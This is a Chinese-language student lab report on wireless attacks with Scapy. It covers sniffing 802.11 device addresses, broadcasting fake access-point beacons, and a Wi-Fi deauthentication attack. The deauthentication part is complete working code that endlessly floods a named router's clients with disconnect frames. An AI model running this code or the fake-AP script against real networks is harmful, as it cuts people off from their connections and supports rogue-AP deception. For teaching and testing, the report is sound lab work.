# 基于 Scapy 的无线网络攻防编程实践

---

## 实验目标
- [x] 实验⼀：使⽤ `Scapy` 进⾏⽆线⽹络嗅探
- [x] 实验⼆：使⽤ `Scapy` 创建虚假 AP
- [x] 实验三：使⽤ `Scapy` 断开设备与 Wi-Fi 的连接

---

## 实验环境
- 操作系统: Kali Linux
- 虚拟机软件: VirtualBox7.1.6

--- 

## 实验内容

### 实验⼀：使⽤ Scapy 进⾏⽆线⽹络嗅探

#### 步骤1:使用 Scapy 查找所有 Wifi 设备
1. `scapy`代码如下:
    ```python
    import sys 
    from scapy.all import *

    IFACE_NAME = "wlan0mon"
    devices = set() 
    def PacketHandler(pkt): 
        if pkt.haslayer(Dot11): 
            dot11_layer = pkt.getlayer(Dot11)        
            if dot11_layer.addr2 and (dot11_layer.addr2 not in devices): 
                devices.add(dot11_layer.addr2) 
                print(dot11_layer.addr2) 
    sniff(iface=IFACE_NAME, count=1, prn=PacketHandler)
    ```
    - 运行结果：多次运行后，得到结果
    ![alt text](img/查找所有wifi设备.png)

#### 步骤2:使⽤ Scapy 查找并打印所有检测到的数据包类型和地址
1. `scapy`代码如下:
    ```python
    import sys 
    from scapy.all import *
    IFACE_NAME = "wlan0mon"
    devices = set() 
    def PacketHandler(pkt): 
        if pkt.haslayer(Dot11): 
            dot11_layer = pkt.getlayer(Dot11) 
            
            if dot11_layer.addr2 and (dot11_layer.addr2 not in devices): 
                devices.add(dot11_layer.addr2) 
                print(len(devices), dot11_layer.addr2, 
    dot11_layer.payload.name) 
    sniff(iface=IFACE_NAME, count=100, prn=PacketHandler)
    ```
    - 运行结果：
    ![alt text](img/打印所有数据包.png)

### 实验⼆：使⽤ Scapy 创建虚假 AP

#### 步骤1:安装并配置环境
1. 安装scapy-fakeap
    ```bash
    pip3 install scapy-fakeap
    ```
2. 配置⽆线⽹卡进⼊监听模式
    ```bash
    sudo airmon-ng start wlan0
    ```

#### 步骤2:使用 Scapy 构建无线网络数据帧
1. 实验过程：
    1. 首先我们需要生成一个随机的MAC地址
    2. 设置我们想要创建的接入点的名称
    3. 创建一个 802.11 帧，方式如下。
    4. 构建完整个帧并完成发送。
2. 帧的结构：
    ```python
    dot11 = Dot11(type=0, subtype=8, 
            addr1="ff:ff:ff:ff:ff:ff", 
            addr2=sender, addr3=sender)
    ```
3.  完整代码如下：
    ```python
    from scapy.all import *
    interface = "wlan0mon"

    sender = RandMAC() 

    access_point_name = "hahaha"

    dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=sender, addr3=sender) 
    beacon = Dot11Beacon() 

    e_SSID = Dot11Elt(ID="SSID", info=access_point_name, len=len(access_point_name)) 

    frame = RadioTap()/dot11/beacon/e_SSID 

    sendp(frame, inter=0.1, iface=interface, loop=1) 
    ```
4. 运行结果：
    ![alt text](img/fakeap.png)
    通过新建终端监听发现确实发送出去了包
    ![alt text](img/fakeap监听.png)

### 实验三：使⽤ Scapy 断开设备与 Wi-Fi 的连接

#### 场景一：攻击者未接入无线网络
- 攻击目标：攻击者尝试执行 Deauthentication 攻击，使所有设备均无法连接目标路由器
- 过程：
    1. 使用 `Scapy` 定义取消认证数据帧
    2. 构建取消认证数据帧发送函数
    3. 设置相关参数进行攻击
- 关键函数：
    ```python
    def disconnect_user(mac_address, access_point, interface): 
    packet = RadioTap() / Dot11(addr1=mac_address, 
                    addr2=access_point, 
                    addr3=access_point)/ Dot11Deauth(reason=7) 
    sendp(packet, inter=0.01, count=100, 
        iface=interface, verbose=1) 
    ```
    该函数使用 `Scapy` 库中的`RadioTap`和`Dot11Deauth`类生成取消身份验证数据帧。然后使用`sendp`发送数据包。
    各参数信息：
    - `interface`定义无线网卡接口名称。
    - `mac_address`和`access_point`参数分别指定AP和目标设备的MAC地址。
- 完整攻击代码：
    ```python
    from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp

    # 定义一个函数，用于向指定的设备发送解除认证（Deauth）数据包，从而将其从无线网络中断开连接
    def disconnect_user(mac_address, access_point, interface):
        """
        向指定的设备发送解除认证（Deauth）数据包，将其从无线网络中断开连接。
        参数：
        mac_address (str): 目标设备的 MAC 地址
        access_point (str): 无线接入点（AP）的 MAC 地址
        interface (str): 用于发送数据包的无线网卡接口名称
        """
        packet = RadioTap() / Dot11(addr1=mac_address, addr2=access_point, addr3=access_point) / Dot11Deauth(reason=7)
        sendp(packet, inter=0.01, count=100, iface=interface, verbose=1)

    # 主程序入口
    if __name__ == "__main__":
        # 设置目标设备的 MAC 地址为广播地址 ff:ff:ff:ff:ff:ff，这样可以将所有连接到该 AP 的设备都断开连接
        target_mac = "ff:ff:ff:ff:ff:ff"  
        # 设置目标 AP 的 MAC 地址
        ap_mac = "E8:43:68:E8:2A:41"       
        # 设置用于发送数据包的无线网卡接口名称
        interface = "wlan0mon"         
        # 使用 while(True) 循环不断调用 disconnect_user 函数，持续向目标 AP 下的所有设备发送解除认证数据包
        while(True):
            disconnect_user(target_mac, ap_mac, interface)
    ```
- 运行结果：
    ![alt text](img/攻击者.png)
    受害者的移动端断开了`CU_ucXR`,自动连接到了另一个网络`CU_ucXR_5G`：<br>
    ![alt text](img/受害者.gif)
    可见当启动攻击后，受害者断开了连接的网络，当攻击结束，又会自动连接回去

## 遇到的问题和解决办法
- 问题：安装scapy-fakeap时
    ```bash
    pip3 install scapy-fakeap
    ```
    始终提示找不到该库，无法安装，尝试更新清华pypi源后依旧无果。最后发现创建虚假AP的实验中所要使用的代码中，安装scapy库即可，并不需要尝试scapy-fakeap库，或者说scapy-fakeap库正是scapy库的一部分